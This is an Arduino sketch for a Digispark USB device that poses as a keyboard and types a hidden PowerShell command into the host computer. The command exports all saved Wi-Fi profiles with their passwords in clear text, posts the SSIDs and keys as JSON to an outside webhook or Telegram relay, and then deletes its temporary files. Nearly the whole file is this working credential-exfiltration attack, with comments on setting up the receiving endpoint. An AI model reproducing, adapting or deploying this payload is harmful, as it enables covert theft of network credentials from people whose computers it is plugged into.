#include "DigiKeyboard.h"
#include <avr/pgmspace.h>

/* ---------------------------------------------------------------------------
   Pick the destination, then fill the placeholder below it.

   0 = any endpoint that takes a JSON POST (webhook.site, webhooktest.net,
       requestbin, your own listener). The capture is readable from the
       endpoint's own page.
   1 = a Telegram relay (`telegram-webhook/` in this repo). Needs the bot token
       and chat id in the URL; the host forwards the POST to the chat.

   One profile still serialises as a bare object, not an array — the host
   accepts either. The -Depth 3 is there so a nested `sharedKey` node cannot
   collapse into `System.Object[]` text before it reaches the chat.
   --------------------------------------------------------------------------- */
#define VIA_TELEGRAM 0

#if VIA_TELEGRAM
  /* https://<host>/<BOT_TOKEN>/<CHAT_ID> — BOT_TOKEN is TELEGRAM_BOT_TOKEN on
     the host. The chat id is in the path because a JSON POST has no form body
     for it to arrive in. */
  #define WEBHOOK_URL "https://telegram-webhook-813c.onrender.com/BOT_TOKEN/CHAT_ID"
  #define J_TO_JSON "ConvertTo-Json -Depth 3"
#else
  /* Paste your webhook URL here, keep the double quotes. */
  #define WEBHOOK_URL "https://webhooktest.net/webhook/PASTE-YOUR-ID-HERE"
  #define J_TO_JSON "ConvertTo-Json"
#endif

#define LED_PIN 1

const char SCRIPT[] PROGMEM =
  "$u='" WEBHOOK_URL "';$d=$env:TEMP+'\\w';mkdir $d -Force|Out-Null;"
  "netsh wlan export profile key=clear folder=$d|Out-Null;"
  "irm $u -Method Post -ContentType 'application/json' -Body "
  "(gci $d\\*.xml|%{$x=[xml](gc -Raw $_.FullName);"
  "[pscustomobject]@{ssid=$x.WLANProfile.name;"
  "password=$x.WLANProfile.MSM.Security.sharedKey.keyMaterial}}|" J_TO_JSON ");"
  "rm $d -Recurse -Force -EA 0";

void typeProgmem(const char *s) {
  char b[2] = {0};
  while ((b[0] = pgm_read_byte(s++))) DigiKeyboard.print(b);
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  DigiKeyboard.delay(2500);
  DigiKeyboard.sendKeyStroke(0);

  digitalWrite(LED_PIN, HIGH);

  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1000);
  DigiKeyboard.print("cmd");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2000);

  DigiKeyboard.print("powershell -nop -w h -c \"");
  typeProgmem(SCRIPT);
  DigiKeyboard.print("\"&exit");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);

  DigiKeyboard.delay(7000);
  digitalWrite(LED_PIN, LOW);
}

void loop() {}
